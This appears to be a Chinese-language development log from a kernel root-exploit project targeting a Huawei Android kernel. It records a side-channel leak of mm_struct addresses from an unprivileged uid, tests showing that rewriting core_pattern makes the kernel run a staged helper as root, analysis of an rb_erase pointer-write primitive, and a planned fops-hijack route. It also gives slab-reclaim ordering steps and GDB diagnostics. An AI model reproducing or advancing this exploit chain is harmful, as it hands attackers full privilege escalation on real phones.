# 第 50 轮：mm 泄漏稳定复现 + 找到真正的提权载体（core_pattern）

> 本轮不再走"栈地址方案"，改按 `LIO-AL00-Proot` 的思路：
> **KernelSnitch 直接给出 `mm_struct` 的内核地址 → 回收它所在的 order-3 slab →
> 用可控内容重占同一物理页 → 得到"地址已知 ∩ 内容可控"的内核对象**，
> 全程不需要 pagemap / kmsg / root。
>
> 本文记录两个已经拿到的、可复现的结果。

---

## 一、KernelSnitch 泄漏已稳定复现（21/21 约束，预测通过）

第 46 轮之后 mm 泄漏其实处于**退化状态**：多轮跑出 `C: confirmed: 0/3`，
被误认为"通道不稳"。本轮定位到根因是**两个编译期默认值太小**，不是通道问题。

### 1.1 根因

| 参数 | 原来 | 应该 | 为什么 |
|---|---|---|---|
| `KS_THREADS` | **512**（Makefile 的 `?=`） | **1024** | pile 强度由"真正进 `FUTEX_WAIT` 的 waiter 数"决定。512 时 pile 76k~88k（35~41x），1024 稳定 88k~93k；128 时只有 50k（22x），是历次失败的直接原因（`notes/ROUND27-MM-LEAK-SUCCESS.md` 附录已记过这条） |
| `KS_SCAN` | **4096** | **32768** | phase A 每页只探一个候选地址，`KS_SCAN` 就是探多少页。4096 页（16MB）里只能撞出 3 个 bucket 冲突 < 门槛 4，于是"通道健康但样本不够" |

这两条都在 `exploit/Makefile` 里以注释写明原因，避免以后又被改回去。

### 1.2 复现结果

```
[ks] mm_struct cache stride=896 slab_bytes=32768 objects_per_slab=36
[ks] uid=2000 ncpu=8 hashsize=2048 mask=0x7ff
[ks] pile attempt 1: made=1024 latency=75648 (35.7x)
[ks] A: made=1024 pile=75648 empty(before)=2120 (35.7x)
[ks] A: scan nslow(>3180)=977
[ks] C: made2=1024 pile=92172 (43.5x)
[ks] C: confirmed: 21
[ks] best=21/21 mm=0xffffffef3776c980
[ks] model predicted_hit=1/1 (100%) predicted_miss=24/24 (100%)
[ks] model accepted: 21 constraints, prediction confirmed
[ks] MM_LEAKED=0xffffffef3776c980
```

日志 `work/logs/ks-scan32k-r4.log`。要点：

- **uid=2000**，无任何 capability
- `21/21`：恢复出的 mm 同时满足 **21 条**独立约束（每条随机命中概率约 1/2048）
- **模型预测**也通过：从未参与拟合的地址里，预测"同桶"的 1 个全慢、
  预测"不同桶"的 24 个全快
- `0xffffffef3776c980` 是**线性映射**地址，`& ~0x7fff` 即 order-3 slab 基址，
  `0xc980 & 0x7fff = 0x4980`，`0x4980 / 0x380 = 21` 整除 → 落在对象边界，
  与 `objsize=896` 自洽

**这条能力就是后续回收的输入，它不需要 root。**

---

## 二、提权载体：`core_pattern` 可用，`modprobe_path` 不可用

拿到写原语之后要"一步变 root"。两个候选都实测过。

### 2.1 `modprobe_path` —— 实测走不通（本内核）

`exploit/tools/probe_modprobe.c`（root 下用 `/proc/sys/kernel/modprobe`
代替尚未到手的写原语，把 `modprobe_path` 指向**静态 ELF** helper，
再用未知 binfmt 触发 `request_module()`）：

```
[mp] direct exec of helper: ok
[mp] modprobe_path after  = '/exploit
[mp] triggering request_module("binfmt-...")
[mp] RESULT: helper did NOT run via request_module
```

内核日志给出确切原因（`work/logs/mp-probe-r2.log`）：

```
request_module: kmod_concurrent_max (0) close to 0 (max_modprobes: 50),
                for module binfmt-0302, throttling...
request_module: modprobe binfmt-0302 cannot be processed,
                kmod busy with 50 threads for more than 5 seconds now
```

`__request_module()`（`kernel/kmod.c:152`）先做
`atomic_dec_if_positive(&kmod_concurrent_max)`，而本内核**启动阶段就把 50 个
名额耗尽了**，于是根本走不到 `call_modprobe()`。**写 `modprobe_path` 在本机
不会有任何可观测效果**，这条经典路径在这里是死的（真机上是否同样耗尽未知，
但不能拿它当验证依据）。

> 顺带排除一个**假失败**：第一次测时 helper 写成 `#!/bin/sh` 脚本，
> 而这套 initramfs 里**根本没有 `/bin/sh`**，`execve` 直接 ENOENT。
> helper 必须是**静态 ELF**（无解释器依赖）。

### 2.2 `core_pattern` —— 实测可用，且真能从 uid 2000 拿 root

`core_pattern` 的 pipe 分支（`fs/coredump.c`）走
`call_usermodehelper_exec()`，**不经过 kmod 计数器**，因此不受上面那条限制。

`exploit/tools/probe_core.c` 做的是**带判别力的**测试——不是"root 下跑一遍
自称成功"（那正是第 34 轮的教训）：

1. root 阶段只做两件 root 才能做的事：写 `core_pattern` 为
   `|/data/local/tmp/h helper`、放开 `core_pipe_limit`；
2. **fork 出 uid 2000 的子进程**，由它自己把 helper（本二进制的拷贝）
   写到 `/data/local/tmp/h` —— 同时验证"普通应用能否布置 payload"；
3. 该 uid-2000 进程打开 `PR_SET_DUMPABLE`（否则 `setuid` 会关掉 core dump，
   第 38 轮的坑）后**真实 SIGSEGV**；
4. 成功判据是**内核调起的** helper 报 `uid=0`。

实测（`work/logs/cp-probe-r2.log`）：

```
[cp] victim uid=2000 euid=2000
[cp] victim staged helper: ok
[cp] victim status=139 signal=11
[cp] marker (/data/local/tmp/marker):
helper_uid=0 helper_euid=0
MARK_CORE_RAN
CapEff:	0000007fffffffff
[cp] RESULT: KERNEL-EXEC-AS-ROOT confirmed (uid-2000 crash -> uid-0 helper)
```

**一个 uid 2000、零 capability 的进程，靠"自己写文件 + 自己段错误"，
让内核以 uid 0 / `CapEff=0x7fffffffff` 执行了它的代码。**

### 2.3 这条结果为整个项目改了什么

在此之前，提权链被卡死在"必须知道 `current->task_struct` 地址"上
（第 33 轮 §10 把这一点列为唯一缺口，因为 `cred` 在 task 里）。
`core_pattern` 把目标换成了**全局符号**：

```
core_pattern 的地址 = /proc/kallsyms 直接可读（uid 2000 亦可）
需要写的字节数 = "|/data/local/tmp/h\0" → 16 字节 → 两次 8 字节写
```

于是**不需要任何 per-task 地址、不需要读内核内存、不需要知道栈**。
只要写原语能写"任意地址任意值"，提权就是两次写 + 一次段错误。

---

## 三、当前进度与下一步

| 环节 | 状态 |
|---|---|
| KernelSnitch 泄漏 `mm_struct`（uid 2000） | ✅ 21/21 约束 + 预测验证 |
| 提权载体（uid 2000 → uid 0 执行） | ✅ `core_pattern`，实测 `CapEff=0x7fffffffff` |
| `modprobe_path` 路径 | ❌ 本内核 kmod 名额耗尽，实测无效 |
| 回收泄漏 mm 所在 order-3 slab | ⬜ 下一步 |
| 用可控内容重占该 32 KiB（已知地址 ∩ 可控内容） | ⬜ |
| GhostLock 写原语（`rb_erase` 指针写） | ⬜ |
| 写 `core_pattern` → 触发 → root | ⬜（载体已验证） |

下一步是回收。参考实现 `refs/ghostlock-hlk-al00/exploit/ghost1.c` 与
`LIO-AL00-Proot/lion-port/src/targets/LIO-AL00/util.c:1190-1460` 给了完整顺序，
其中三条约束必须照做（否则 27~29 轮的"丢弃了但抢不到"会重演）：

1. **`close(memfd_leak)` 必须发生在 drain 之前** —— 先让 slab 变空（此时仍
   frozen），再让 `put_cpu_partial` 溢出触发 `unfreeze_partials`，
   空 slab 才会进 node partial 链表并被 `discard_slab()`；
   顺序反了它就只是挂在 partial 链表上，永远不再被看一眼。
2. **丢弃前把 `free_area[3]` 吸空**（`order3_hold_begin`）—— 否则刚还回去的
   32 KiB 沉在长链表尾部，spray 取不到。
3. **丢弃与 spray 之间不能有任何 mm_struct 分配**（连 `track_mm_page()` 这种
   打开 tracefs 的动作都会顺手用掉一页）。

---

## 四、证据文件

| 文件 | 内容 |
|---|---|
| `work/logs/ks-scan32k-r4.log` | mm 泄漏 21/21 |
| `work/logs/mp-probe-r2.log` | `modprobe_path` 失败 + kmod 节流日志 |
| `work/logs/cp-probe-r2.log` | `core_pattern` uid2000→uid0 |
| `exploit/tools/probe_modprobe.c` | 载体探针 1 |
| `exploit/tools/probe_core.c` | 载体探针 2（带判别力） |
| `exploit/Makefile` | `KS_THREADS`/`KS_SCAN` 默认值与理由 |

---

## 五、回收的第一次尝试（仍未拿到页）

按第三节的三条约束改了 `exploit/tools/mm_reclaim_probe.c`：

1. **把 leaker 释放移到 drain 之前**（原来 shrink 在前）。这是本轮最重要的一处
   修正：`shrink` 先跑会把目标 slab 在**仍持有 1 个活对象**时就解冻并挂到 node
   partial 链表，之后最后一个对象释放时不再经过 `put_cpu_partial` 的
   `__unfreeze_partials` 路径，`discard_slab()` 永远不会被触发。
2. **删掉 drain 与 spray 之间的 procfs 采样**（`report_mm_cache`）。打开任何文件
   都会分配 `struct file/dentry/inode`，正好在"已归还 buddy、尚未被 spray 取走"
   这个窗口里偷走目标页。参考实现用注释明确警告过同一个坑。
3. **去掉"必须是 64K 区域下半"的硬门禁**。原逻辑 bit15=1 就整轮放弃
   （`retry needed`），理由是"下半才能与上面的 buddy 合并"。这个理由不成立：
   上半的 buddy 在下面，只要它是空闲的照样合并，只是 `expand()` 拆分时先把
   **低半**给第一个 order-3 请求、本块留给第二个请求；而 spray 有 256 次分配，
   多一次分配没有代价。实测这一改动让跑完整整省掉一次重跑
   （`r50-reclaim-r3.log` 首次出现 `is the upper half (bit15=1); ... not a rerun`）。

### 结果：mm 泄漏与 spray 都正常，但**目标 slab 没有被丢弃**

```
[ks] best=17/17 mm=0xffffffccf7329500
[reclaim] target 0xffffffccf7328000 is the upper half (bit15=1); ...
[reclaim] before free:      total_objects=792 slabs=22 partial=14 objects_partial=392 cpu_slabs=4
[reclaim] after seed/pre free: total_objects=792 slabs=22 partial=14 objects_partial=392 cpu_slabs=4
[reclaim] order3 spray: armed=1 xattr=256
[reclaim] after spray:      total_objects=792 slabs=22 partial=14 objects_partial=392 cpu_slabs=4
[reclaim] mm slabs 22 -> 22 -> 22; dma slabs 5 -> 6 -> 70; prefill=16 burst=512
```

`total_objects` 全程 792 不变，说明**目标 slab 从未离开 mm_struct 缓存**，
`discard_slab()` 一次都没命中。`dma slabs 6 -> 70` 只证明 spray 确实进了
kmalloc 侧（242 个新 slab），与目标无关。

也就是说：**这次改动修掉了两个确实错误的顺序/门禁，但没能让丢弃发生**，
与第 28–29 轮"丢弃了但抢不到"是**不同的失败点**——现在是连丢弃都没到。

### 下一步要查的具体点

`before free` 与 `after seed/pre free` 完全相同（`partial=14`、
`objects_partial=392`、`cpu_slabs=4`），这提示 seed/pre 的释放**没有产生
预期的 partial 变化**，需要在 `__slab_free` 的丢弃分支上直接打点确认：

1. leaker 的 mm 到底有没有真正被释放（`/proc/<pid>/mem` 的引用是否已全关、
   `waitpid` 之后 mm 引用计数是否归零）——可以用 GDB 读 `mm->mm_count`
2. 16 次 seed 释放是否**落在同一个 CPU**（日志只说"free phase pinned to cpu 2"，
   但进程退出时的 mm 释放发生在最后持有者所在 CPU，未必是 cpu 2）
3. `nr_partial` 在目标 slab 释放瞬间的真实值（用户态只能间接推断，
   需要 kprobe 或 GDB 断点）

这一层必须用 GDB 直接观测，继续从 `/proc/slabinfo` 反推已经证明会误导
（第 28 轮 §12 的教训）。

---

## 六、写原语的精确语义（DWARF 定案，**推翻本文 §2.3 的"一次写打 core_pattern"**）

用 DWARF 把 `rt_mutex_adjust_prio_chain` 里**唯一**的 `brk #0x800`
（`0xffffff800811e888`，函数内 6 个 `b.ne` 指向它）映射回源码：

```
rt_mutex_top_waiter   kernel/locking/rtmutex_common.h:69
rt_mutex_adjust_prio_chain   kernel/locking/rtmutex.c:784
```

`rtmutex_common.h:62-74`（**华为版本没有 NULL 检查**）：

```c
static inline struct rt_mutex_waiter *rt_mutex_top_waiter(struct rt_mutex *lock)
{
	struct rt_mutex_waiter *w;
	w = rb_entry(lock->waiters.rb_leftmost, struct rt_mutex_waiter, tree_entry);
	BUG_ON(w->lock != lock);      /* <- 就是那个 brk */
	return w;
}
```

两条直接后果：

1. **`lock->waiters_leftmost` 不能为 NULL**（`rb_entry(NULL)` 仍是 NULL，
   接着 `w->lock` 解引用 NULL+0x38 → fault）。必须指向一个
   `->lock == lock` 的 waiter。**而这个 waiter 不必是 A**——它可以在我们自己的
   页 S 里，于是**不需要知道 A 的栈地址**就能满足这个断言。

2. **写是"指针写"，不是"任意值写"。** `__rb_erase_augmented` 的单子节点路径
   （`include/linux/rbtree_augmented.h:176-190`）：

```c
pc = node->__rb_parent_color;
parent = __rb_parent(pc);
__rb_change_child(node, child, parent, root);   /* 写入 */
if (child) { child->__rb_parent_color = pc; rebalance = NULL; }   /* 副作用 */
```

   - `parent = *(A+0x00) & ~3`（**我们控制**）→ 设 `parent = TARGET-8`，
     则 `parent->rb_right`（偏移 +8）= `TARGET`，于是 `*(TARGET) = child`
   - `child = *(A+0x08)`（**我们控制**）→ 即写入值 VALUE
   - **副作用**：`if (child) *(VALUE) = pc`。所以 **VALUE 必须是一个合法、
     可写的内核指针**，否则立刻解引用野指针崩溃

因此 `core_pattern = "|/tmp/h\0"` 这种**写一段字符串**是**做不到**的：
`0x00682f706d742f7c` 不是指针，副作用那一步就会崩。

这也解释了参考实现为什么从来不写 `modprobe_path` / `core_pattern`，
而是写 `init_cred`、`ashmem_misc.fops` 这类**指针字段**。

### 修正后的提权路线（指针目标）

```
一次指针写：*(ashmem_misc.fops) = S + FOPS_OFF
            （VALUE = S+FOPS_OFF 是合法内核指针，副作用落在我们页内，无害）
→ 打开 /dev/ashmem，其 f_op 已是我们的 fake_fops 表
→ read/write/ioctl 重定向到真实内核函数（地址由 /proc/kallsyms 直接给，uid2000 可读）
→ 得到任意内核读/写通道
→ 再通过这条通道把 core_pattern 逐字节写成 "|/tmp/h"
→ 触发 core dump → uid 0
```

这正是 `LIO-AL00-Proot` 的 fops 路线。它同时避开了两件事：
**不需要 task_struct 地址**，**不需要知道栈地址 A**。

已确认的可用全局符号（`build/System.map`，运行时加 slide；本内核
`kptr_restrict=0` 故 `/proc/kallsyms` 直接给运行时地址）：

```
ffffff800a6e3bd0  ashmem_misc
ffffff80096fdef0  ashmem_fops
```

---

## 七、回收诊断：所有计数器逐字节不变（第 50 轮末）

在关键窗口加了逐步采样（`report_mm_cache("DIAG after leak close")` /
`"DIAG after drain"`），一次完整运行（`work/logs/r50-diag-r4.log`，泄漏 19/19）得到：

```
before free:            total_objects=756 slabs=21 partial=14 objects_partial=392 cpu_slabs=3
after seed/pre free:    total_objects=756 slabs=21 partial=14 objects_partial=392 cpu_slabs=3
DIAG after leak close:  total_objects=756 slabs=21 partial=14 objects_partial=392 cpu_slabs=3
DIAG after drain:       total_objects=756 slabs=21 partial=14 objects_partial=392 cpu_slabs=3
after spray:            total_objects=756 slabs=21 partial=14 objects_partial=392 cpu_slabs=3
```

**五个阶段完全相同**，连"释放 34 个 pre 对象"这一步都没有体现。
先排除了采样本身的问题：`slab_sysfs()` 每次都 `open` 一个**新 fd** 并读一次，
没有缓冲/偏移复用的 bug；数值也随运行变化（21 vs 22），说明是活的。

所以要么**对象根本没被释放**，要么**这套 sysfs 计数不反映这些释放**。

顺带把内核侧的判定条件读清楚了（`mm/slub.c`，vendor 树）：

- `__slab_free()`：`if ((!new.inuse || !prior) && !was_frozen)` ——
  满 slab 的**第一次**释放会把它冻结并 `put_cpu_partial()`；
  之后 `was_frozen` 直接 `FREE_FROZEN` 返回，**永不丢弃**。
- `put_cpu_partial(drain)`：只有**已有链的 `pobjects > s->cpu_partial`** 才调用
  `unfreeze_partials()`。
- `unfreeze_partials()`:2430：`!new.inuse && n->nr_partial >= s->min_partial` → 丢弃。

即：**空 slab 只有在"已冻结 + 已空 + 恰好在一次 drain 中被解冻"时才会被丢弃**，
且 drain 由"链上已有空闲对象数"触发，而不是"又释放了一个对象"。

### 已取到的地面真值参数

DWARF（`build/kout-arm64/vmlinux`）：

```
struct mm_struct: mmap 0 | mmap_base 32 | mm_users 0x48 | mm_count 0x4c
                  start_stack 0x120 | owner 0x318
```

工具链自带 `aarch64-linux-gdb`，QEMU 可用 `-s`/`-gdb tcp::1247`（`run-exploit.sh`
的 `QEMU_DEBUG=1`）。**下一步必须用 GDB 读 `mm+0x48`/`mm+0x4c`**：
若 `mm_count != 0` 就能确定"mm 没被释放"，若为 0 则问题在 slab 侧。
这是唯一能结束"计数器不动"这个二义性的手段。

---

## 八、★ 回收失败的根因：`mm` 从未被释放（GDB 实测）

用 `aarch64-linux-gdb` 通过 QEMU gdbstub（`QEMU_DEBUG=1` → `-gdb tcp::1247`）
在 drain 之后直接读泄漏到的 `mm_struct`（`work/diag/gdbout.txt`）：

```
parsed MM=0xfffffff077337a80
0xfffffff077337ac8: 0x00000000     <- mm_users  (偏移 0x48)
0xfffffff077337acc: 0x00000008     <- mm_count  (偏移 0x4c)
```

**`mm_users = 0`，但 `mm_count = 8`** —— 正好一个 vCPU 一份引用。

### 这意味着什么

`mm_users` 归零说明"用这个地址空间的用户任务都退出了"，但 `mm_count` 不为零，
所以 `__mmdrop()` 不会被调用，`mm_struct` **仍然分配在 slab 里**。

这解释了此前所有反常现象：五个阶段的 `total_objects / slabs / partial /
objects_partial / cpu_slabs` **逐字节不变**——不是采样坏了，也不是 SLUB 记账特殊，
而是**一个对象都没有被释放过**。在此之前所有关于"丢弃顺序""per-CPU 链表""伙伴合并"
的分析都是在讨论一个根本没发生的释放。

### 那 8 个引用是什么

一个 vCPU 一份，指向 `active_mm`（惰性 TLB）：某 CPU 在跑内核线程
（kworker / ksoftirqd / swapper）而当时 `current->mm` 是这个 mm 时，
它在切走之前会对它 `mmgrab()`。这些引用**不在任务引用里**，
所以杀进程、关 memfd 都不会让它们消失——必须让那些 CPU **真正切到别的任务**。

这一条也解释了为什么第 27–29 轮偶尔能看到 `slabs 21 -> 20`（丢弃真的发生过）：
那是碰上了一个所有 CPU 恰好都已切走的时刻，属于偶然，不是代码正确。

### 修法（两条，都是本轮加的）

1. **`drop_active_mm()`**：在 leaker 释放之后，给每个 CPU 各发一个短暂线程，
   让每个 CPU 都发生一次调度切换，从而放掉借用引用；重复 8 轮。
2. **丢弃改用 `shrink`，且放在 leaker 释放之后**（原来是放在之前，属于顺序错误）。
   理由在 `mm/slub.c` 里：
   - `__kmem_cache_shrink():4348` 先 `flush_all(s)` →
     `on_each_cpu_cond(...)` 对**每个 CPU** 跑 `__flush_cpu_slab()`，
     其中调用 `unfreeze_partials()`，所以目标 slab 冻结在哪个 CPU 的链上都不再重要；
   - 同一函数的第二趟遍历 node partial 链表，
     `if (free == page->objects) { ... discard_slab(s, page); }` ——
     **不检查 `min_partial`**，全空的 slab 一律丢弃。

对比 `__slab_free` 的路径：那里要求"已解冻 + 已空 + `nr_partial >= min_partial`"，
且 drain 只在"已有链 pobjects > cpu_partial"时发生，全部依赖不可控的 CPU 归属。
所以 `shrink` 是这台内核上唯一**可控**的丢弃杠杆。
